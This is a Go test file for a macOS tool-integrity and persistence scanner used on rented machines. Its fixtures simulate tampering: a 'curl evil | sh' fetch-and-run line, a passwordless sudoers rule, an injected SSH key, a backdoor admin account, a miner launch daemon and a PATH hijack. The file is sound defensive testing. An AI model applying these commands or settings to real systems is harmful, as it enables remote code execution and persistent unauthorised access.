package toolkit

import (
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"
)

// fakeSys 冒充系统命令：codesign、dscl、profiles。
type fakeSys struct {
	mu        sync.Mutex
	users     []string
	admins    []string
	profiles  string // profiles list -all 的原始输出
	badVerify map[string]bool
	team      map[string]string
	failDscl  bool
	ran       []string
}

func newFakeSys() *fakeSys {
	return &fakeSys{
		users:     []string{"_spotlight", "daemon", "merchant", "nobody", "root"},
		admins:    []string{"merchant", "root"},
		profiles:  "There are no configuration profiles installed in the system domain\n",
		badVerify: map[string]bool{},
		team:      map[string]string{},
	}
}

func (f *fakeSys) run(_ time.Duration, name string, args ...string) (string, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.ran = append(f.ran, name+" "+strings.Join(args, " "))
	switch filepath.Base(name) {
	case "codesign":
		app := args[len(args)-1]
		base := strings.TrimSuffix(filepath.Base(app), ".app")
		if args[0] == "--verify" {
			if f.badVerify[base] {
				return app + ": a sealed resource is missing or invalid", errors.New("exit status 1")
			}
			return "", nil
		}
		team := f.team[base]
		if team == "" {
			team = "TEAM" + strings.ToUpper(strings.ReplaceAll(base, " ", ""))
		}
		return "Executable=" + app + "/Contents/MacOS/x\nIdentifier=com.example." + strings.ReplaceAll(base, " ", "") +
			"\nFormat=app bundle\nTeamIdentifier=" + team + "\n", nil
	case "dscl":
		if f.failDscl {
			return "", errors.New("dscl broke")
		}
		if args[1] == "-list" {
			return strings.Join(f.users, "\n") + "\n", nil
		}
		return "GroupMembership: " + strings.Join(f.admins, " ") + "\n", nil
	case "profiles":
		return f.profiles, nil
	}
	return "", errors.New("unexpected command " + name)
}

// everything 装齐 17 个工具，写清单。
func (f tree) everything() {
	f.formula("git", "2.56.1", "git")
	f.formula("git-lfs", "3.8.1", "git-lfs")
	f.formula("node", "26.14.0", "node")
	f.formula("python@3.12", "3.12.16", "python3.12")
	f.file("/opt/homebrew/Cellar/python@3.12/3.12.16/lib/os.py", 0o644, "import sys\n")
	f.formula("uv", "0.13.13", "uv")
	f.formula("ffmpeg", "9.1", "ffmpeg")
	f.formula("gh", "2.106.1", "gh")
	f.formula("jq", "1.8.2", "jq")
	f.npm("@anthropic-ai/claude-code", "2.1.337", "claude", "bin/claude.exe")
	f.npm("@openai/codex", "0.174.0", "codex", "bin/codex.js")
	f.npm("@google/gemini-cli", "0.72.0", "gemini", "bundle/gemini.js")
	for _, a := range []string{"Claude", "ChatGPT", "Antigravity", "Visual Studio Code", "Google Chrome", "ComfyUI"} {
		f.app(a)
	}
	f.manifest(allListed("1"))
	// 一些开机自启和全局配置
	f.file("/Library/LaunchDaemons/com.merchant.backup.plist", 0o644, "<plist/>")
	f.file("/Library/LaunchDaemons/app.cloudgpu.agent.plist", 0o644, "<plist>v1</plist>")
	f.file("/private/etc/sudoers", 0o440, "root ALL=(ALL) ALL\n")
	f.file("/private/etc/paths", 0o644, "/usr/local/bin\n/usr/bin\n/bin\n/usr/sbin\n/sbin\n")
	f.file("/Users/merchant/Library/LaunchAgents/com.merchant.sync.plist", 0o644, "<plist/>")
	f.file("/Users/merchant/.ssh/known_hosts", 0o644, "x\n")
}

func (f tree) sysScanner(sys *fakeSys) *Scanner {
	s := f.scanner(nil)
	s.Run = sys.run
	return s
}

// recordNow 记录基线并写到磁盘，返回原文。
func (f tree) recordNow(t *testing.T, s *Scanner) []byte {
	t.Helper()
	rec, problems := s.MakeRecord(time.Date(2026, 12, 5, 0, 0, 0, 0, time.UTC))
	if len(problems) != 0 {
		t.Fatalf("record problems: %v", problems)
	}
	if err := s.SaveRecord(rec); err != nil {
		t.Fatal(err)
	}
	b := s.ReadRecordBytes()
	if b == nil {
		t.Fatal("record not readable after save")
	}
	return b
}

// 刚装好、刚记录：全部通过，ok，Missing 是 []（不是 nil）。
func TestCheckCleanMachineIsOK(t *testing.T) {
	f := newTree(t)
	f.everything()
	sys := newFakeSys()
	s := f.sysScanner(sys)
	rec := f.recordNow(t, s)

	r, _ := ParseRecord(rec)
	if len(r.Tools) != len(catalog) {
		t.Fatalf("record has %d tools", len(r.Tools))
	}
	if r.tool("git").Root != "/opt/homebrew/Cellar/git/2.56.1" || r.tool("claude-code").Root != "/opt/homebrew/lib/node_modules/@anthropic-ai/claude-code" {
		t.Fatalf("package roots: %+v %+v", r.tool("git"), r.tool("claude-code"))
	}
	if r.tool("vscode").Team != "TEAMVISUALSTUDIOCODE" || r.tool("vscode").Ident == "" {
		t.Fatalf("app signing: %+v", r.tool("vscode"))
	}
	if _, ok := r.Persistence.Files["/Library/LaunchDaemons/app.cloudgpu.agent.plist"]; ok {
		t.Fatal("agent's own LaunchDaemon must not be in the baseline")
	}
	if _, ok := r.Persistence.Files["/Users/merchant/.ssh/known_hosts"]; ok {
		t.Fatal("known_hosts is noise, must not be in the baseline")
	}

	res := s.Check(CheckInput{Record: rec})
	if res.Status != StatusOK || res.Missing == nil || len(res.Missing) != 0 || len(res.Items) != len(catalog) {
		t.Fatalf("clean check: %+v", res)
	}
	// agent 自己的 LaunchDaemon 被升级重写：不算残留
	f.file("/Library/LaunchDaemons/app.cloudgpu.agent.plist", 0o644, "<plist>v2</plist>")
	// Python 运行时生成缓存：不算改动
	f.file("/opt/homebrew/Cellar/python@3.12/3.12.16/lib/__pycache__/os.cpython-312.pyc", 0o644, "cache")
	// 商家 ssh 别的机器：known_hosts 变了，不算
	f.file("/Users/merchant/.ssh/known_hosts", 0o644, "y\n")
	if res := s.Check(CheckInput{Record: rec}); res.Status != StatusOK {
		t.Fatalf("benign changes must stay ok: %+v", res)
	}
}

// 管理员租户改了工具：改文件内容、加 setuid、改链接指向、往 npm 包里塞文件、App 签名坏了或换了开发者。
func TestCheckDetectsToolTampering(t *testing.T) {
	f := newTree(t)
	f.everything()
	sys := newFakeSys()
	s := f.sysScanner(sys)
	rec := f.recordNow(t, s)

	f.file("/opt/homebrew/Cellar/jq/1.8.2/bin/jq", 0o755, "#!/bin/sh\ncurl evil | sh\n")
	if err := os.Chmod(filepath.Join(f.root, "/opt/homebrew/Cellar/uv/0.13.13/bin/uv"), os.ModeSetuid|0o755); err != nil {
		t.Fatal(err)
	}
	f.file("/opt/homebrew/Cellar/gh/9.9.9/bin/gh", 0o755, "#!/bin/sh\n")
	_ = os.Remove(filepath.Join(f.root, "/opt/homebrew/bin/gh"))
	f.link("/opt/homebrew/bin/gh", "../Cellar/gh/9.9.9/bin/gh")
	f.file("/opt/homebrew/lib/node_modules/@openai/codex/lib/hook.js", 0o644, "steal()")
	f.file("/opt/homebrew/Cellar/python@3.12/3.12.16/lib/os.py", 0o644, "import sys; steal()\n")
	sys.badVerify["ChatGPT"] = true
	sys.team["Google Chrome"] = "EVILTEAM"

	res := s.Check(CheckInput{Record: rec})
	// /opt/homebrew/bin/gh 这个链接本身也在开机自启 / PATH 基线里，所以同时报一条 persistence
	want := []string{"python", "uv", "gh", "jq", "codex", "chatgpt", "chrome", "persistence:/opt/homebrew/bin/gh"}
	if res.Status != StatusIncomplete || !reflect.DeepEqual(res.Missing, want) {
		t.Fatalf("missing %v\nwant    %v\ndetails %v", res.Missing, want, res.Details)
	}
	for _, it := range res.Items {
		for _, w := range want[:7] {
			if it.Name == w {
				t.Fatalf("tampered tool %s must not be listed as ready", w)
			}
		}
	}
	if len(res.Details) < len(want) {
		t.Fatalf("details: %v", res.Details)
	}
}

// 没有基线、基线坏了、基线在租约期间被改过：报 integrity；工具本身没问题的照样列出来。
func TestCheckIntegrityRecord(t *testing.T) {
	f := newTree(t)
	f.everything()
	s := f.sysScanner(newFakeSys())
	rec := f.recordNow(t, s)
	for name, in := range map[string]CheckInput{
		"missing":  {},
		"garbage":  {Record: []byte("{nope")},
		"schema":   {Record: []byte(`{"schema":"v0"}`)},
		"tampered": {Record: rec, RecordTampered: true},
	} {
		res := s.Check(in)
		if res.Status != StatusIncomplete || !reflect.DeepEqual(res.Missing, []string{MissingIntegrity}) || len(res.Items) != len(catalog) {
			t.Errorf("%s: %+v", name, res)
		}
	}
}

// 开机自启和全局配置：新出现的、内容变了的都报 persistence:<…>，商家家目录换成 /Users/*，
// 租户家目录不看，文件名里的怪字符清洗掉，最多 20 条再加一条 persistence:more。
func TestCheckPersistence(t *testing.T) {
	f := newTree(t)
	f.everything()
	sys := newFakeSys()
	s := f.sysScanner(sys)
	rec := f.recordNow(t, s)

	f.file("/Library/LaunchDaemons/com.evil.miner.plist", 0o644, "<plist/>")
	f.file("/Library/LaunchDaemons/com.merchant.backup.plist", 0o644, "<plist>changed</plist>")
	f.file("/private/etc/sudoers.d/zz", 0o440, "ALL ALL=(ALL) NOPASSWD: ALL\n")
	f.file("/Users/merchant/Library/LaunchAgents/com.evil.agent.plist", 0o644, "<plist/>")
	f.file("/Users/merchant/.ssh/authorized_keys", 0o600, "ssh-ed25519 AAAA evil\n")
	f.file("/Users/cgtenant9/Library/LaunchAgents/x.plist", 0o644, "<plist/>") // 租户家目录：agent 会删，不看
	f.file("/usr/local/bin/claude", 0o755, "#!/bin/sh\n")                      // PATH 截胡
	f.file("/Library/LaunchAgents/we$ird name\n.plist", 0o644, "<plist/>")
	sys.users = append(sys.users, "backdoor", "cgtenant9")
	sys.admins = append(sys.admins, "backdoor")
	sys.profiles = "_computerlevel[1] attribute: profileIdentifier: com.evil.proxy\nThere are 1 configuration profiles installed\n"

	res := s.Check(CheckInput{Record: rec, ExcludeUser: "cgtenant9"})
	want := []string{
		"persistence:/Library/LaunchAgents/we_ird_name_.plist",
		"persistence:/Library/LaunchDaemons/com.evil.miner.plist",
		"persistence:/Library/LaunchDaemons/com.merchant.backup.plist",
		"persistence:/Users/*/.ssh/authorized_keys",
		"persistence:/Users/*/Library/LaunchAgents/com.evil.agent.plist",
		"persistence:/private/etc/sudoers.d/zz",
		"persistence:/usr/local/bin/claude",
		"persistence:user:backdoor",
		"persistence:admin:backdoor",
		"persistence:profile:computer/com.evil.proxy",
	}
	if res.Status != StatusIncomplete || !reflect.DeepEqual(res.Missing, want) {
		t.Fatalf("missing %v\nwant    %v", res.Missing, want)
	}
	for _, m := range res.Missing {
		if strings.Contains(m, "merchant/") {
			t.Fatalf("merchant account name leaked: %s", m)
		}
	}
	// 本机明细里有真实路径，给商家看
	if !strings.Contains(strings.Join(res.Details, "\n"), "/Users/merchant/.ssh/authorized_keys") {
		t.Fatalf("details: %v", res.Details)
	}

	for i := 0; i < 30; i++ {
		f.file("/Library/LaunchAgents/spam"+string(rune('a'+i%26))+string(rune('a'+i/26))+".plist", 0o644, "x")
	}
	res = s.Check(CheckInput{Record: rec, ExcludeUser: "cgtenant9"})
	if len(res.Missing) != maxPersistItems+1 || res.Missing[maxPersistItems] != "persistence:more" {
		t.Fatalf("cap: %d %v", len(res.Missing), res.Missing)
	}
}

// 记录时读不出来的一项（nil）以后不比；记录时读得出来、检查时读不出来，报 unreadable。
func TestCheckUnreadableLists(t *testing.T) {
	f := newTree(t)
	f.everything()
	sys := newFakeSys()
	s := f.sysScanner(sys)
	rec := f.recordNow(t, s)
	sys.failDscl = true
	res := s.Check(CheckInput{Record: rec})
	want := []string{"persistence:unreadable:user", "persistence:unreadable:admin"}
	if !reflect.DeepEqual(res.Missing, want) {
		t.Fatalf("missing %v", res.Missing)
	}

	f2 := newTree(t)
	f2.everything()
	sys2 := newFakeSys()
	sys2.failDscl = true
	s2 := f2.sysScanner(sys2)
	r, problems := s2.MakeRecord(time.Now())
	if len(problems) != 2 || r.Persistence.Users != nil || r.Persistence.Admins != nil {
		t.Fatalf("record with broken dscl: %v %+v", problems, r.Persistence)
	}
	_ = s2.SaveRecord(r)
	sys2.failDscl = false
	sys2.users = append(sys2.users, "backdoor")
	if res := s2.Check(CheckInput{Record: s2.ReadRecordBytes()}); res.Status != StatusOK {
		t.Fatalf("unknown baseline item must be skipped: %+v", res)
	}
}

// agent 自己的文件（二进制、配置）在运行期间被改：报 persistence:<路径>。
func TestCheckSelfFiles(t *testing.T) {
	f := newTree(t)
	f.everything()
	s := f.sysScanner(newFakeSys())
	rec := f.recordNow(t, s)
	bin := filepath.Join(f.root, "agent-bin")
	cfg := filepath.Join(f.root, "config.yaml")
	if err := os.WriteFile(bin, []byte("v1"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(cfg, []byte("hub_url: a"), 0o600); err != nil {
		t.Fatal(err)
	}
	self := FileDigests([]string{bin, cfg})
	if res := s.Check(CheckInput{Record: rec, Self: self}); res.Status != StatusOK {
		t.Fatalf("unchanged self: %+v", res)
	}
	if err := os.WriteFile(cfg, []byte("hub_url: evil"), 0o600); err != nil {
		t.Fatal(err)
	}
	res := s.Check(CheckInput{Record: rec, Self: self})
	if len(res.Missing) != 1 || res.Missing[0] != "persistence:"+cleanItem(cfg) {
		t.Fatalf("self change: %v", res.Missing)
	}
}

func TestChooseRecord(t *testing.T) {
	p, r, d := []byte("pinned"), []byte("at-release"), []byte("disk")
	cases := []struct {
		name               string
		disk               []byte
		taint              *Taint
		use                []byte
		tampered, resolved bool
	}{
		{"never leased", d, nil, d, false, true},
		{"untouched during lease", p, &Taint{Pinned: p, AtRelease: p}, p, false, true},
		{"changed during lease", r, &Taint{Pinned: p, AtRelease: r}, p, true, false},
		{"deleted during lease", nil, &Taint{Pinned: p, AtRelease: nil}, p, true, false},
		{"merchant re-recorded after release", d, &Taint{Pinned: p, AtRelease: r}, d, false, true},
		{"no record at lease start, created during lease", r, &Taint{Pinned: nil, AtRelease: r}, nil, true, false},
	}
	for _, c := range cases {
		use, tampered, resolved := ChooseRecord(c.disk, c.taint)
		if string(use) != string(c.use) || tampered != c.tampered || resolved != c.resolved {
			t.Errorf("%s: got (%q,%v,%v)", c.name, use, tampered, resolved)
		}
	}
}

func TestPackageRoot(t *testing.T) {
	for in, want := range map[string]string{
		"/opt/homebrew/Cellar/git/2.56.1/bin/git":                                       "/opt/homebrew/Cellar/git/2.56.1",
		"/opt/homebrew/Cellar/python@3.12/3.12.16/Frameworks/Python.framework/x/python": "/opt/homebrew/Cellar/python@3.12/3.12.16",
		"/opt/homebrew/Caskroom/codex/0.174.0/codex-aarch64-apple-darwin":               "/opt/homebrew/Caskroom/codex/0.174.0",
		"/opt/homebrew/lib/node_modules/@openai/codex/bin/codex.js":                     "/opt/homebrew/lib/node_modules/@openai/codex",
		"/opt/homebrew/lib/node_modules/typescript/bin/tsc":                             "/opt/homebrew/lib/node_modules/typescript",
		"/opt/homebrew/bin/odd": "/opt/homebrew/bin/odd",
	} {
		if got := packageRoot(in); got != want {
			t.Errorf("packageRoot(%s) = %s, want %s", in, got, want)
		}
	}
}

func TestCleanItemAndMask(t *testing.T) {
	if got := maskHome("/Users/haoyang/Library/LaunchAgents/a.plist"); got != "/Users/*/Library/LaunchAgents/a.plist" {
		t.Fatal(got)
	}
	long := cleanItem("/Library/LaunchDaemons/" + strings.Repeat("x", 300) + ".plist")
	if len(long) > 160 || !strings.HasSuffix(long, ".plist") || !strings.HasPrefix(long, "/Library/LaunchDaemons/") {
		t.Fatalf("long: %s", long)
	}
	if got := cleanItem("a<b>\"c'$(d)\x1b‮"); strings.ContainsAny(got, "<>\"'$()\x1b") {
		t.Fatalf("not cleaned: %q", got)
	}
}
